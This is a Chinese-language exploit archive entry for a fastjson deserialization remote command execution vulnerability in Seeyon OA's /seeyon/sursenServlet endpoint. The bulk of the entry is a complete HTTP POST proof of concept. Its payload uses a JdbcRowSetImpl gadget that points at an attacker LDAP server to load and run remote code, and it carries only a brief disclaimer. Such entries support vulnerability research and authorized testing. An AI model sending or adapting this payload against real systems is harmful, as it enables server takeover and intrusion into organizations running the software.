---
title: 致远OA /seeyon/sursenServlet 命令执行漏洞
cve: ''
severity: 严重
type: 远程命令执行
vendor: 致远
product: 致远
published: '2022-01-26'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2022-3268.html
biupoc_url: https://poc.biu.life/ti/BhmWUdHf4pVf0LxUO3QNvzxtJpFp1HWlVZgd0sH8AYFtHnjlK_YaUedLIoqACouHoB6rjrnHKRXqspMzzcBqvFxCAwXDgUGLZfcQVQ
references:
- https://www.ddpoc.com/DVB-2022-3268.html
---

# 致远OA /seeyon/sursenServlet 命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BhmWUdHf4pVf0LxUO3QNvzxtJpFp1HWlVZgd0sH8AYFtHnjlK_YaUedLIoqACouHoB6rjrnHKRXqspMzzcBqvFxCAwXDgUGLZfcQVQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：远程命令执行
- **影响产品**：致远
- **收录日期**：2022-01-26
- **PoC 状态**：Public

## 描述

北京致远互联软件股份有限公司成立于2002年，总部设立在北京，是一家始终专注于协同管理软件领域的高新技术企业，为客户提供专业的协同管理软件产品、解决方案、平台及云服务，是中国协同管理软件领域的开创者。旗下致远OA/seeyon/sursenServlet存在fastjson反序列化漏洞，攻击者可通过该漏洞获取系统权限。

## PoC

```http
POST /seeyon/sursenServlet HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 198
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 6.1; WOW64; rv:54.0) Gecko/20100101 Firefox/54.0

sursenData={"name":{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"},"f":{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://[REDACTED]/nYMfg","autoCommit":"true"}}
```

独立文件：[`pocs/2022/2022_致远oa-seeyon-sursenservlet-命令执行漏洞.http`](../../pocs/2022/2022_致远oa-seeyon-sursenservlet-命令执行漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2022-3268.html
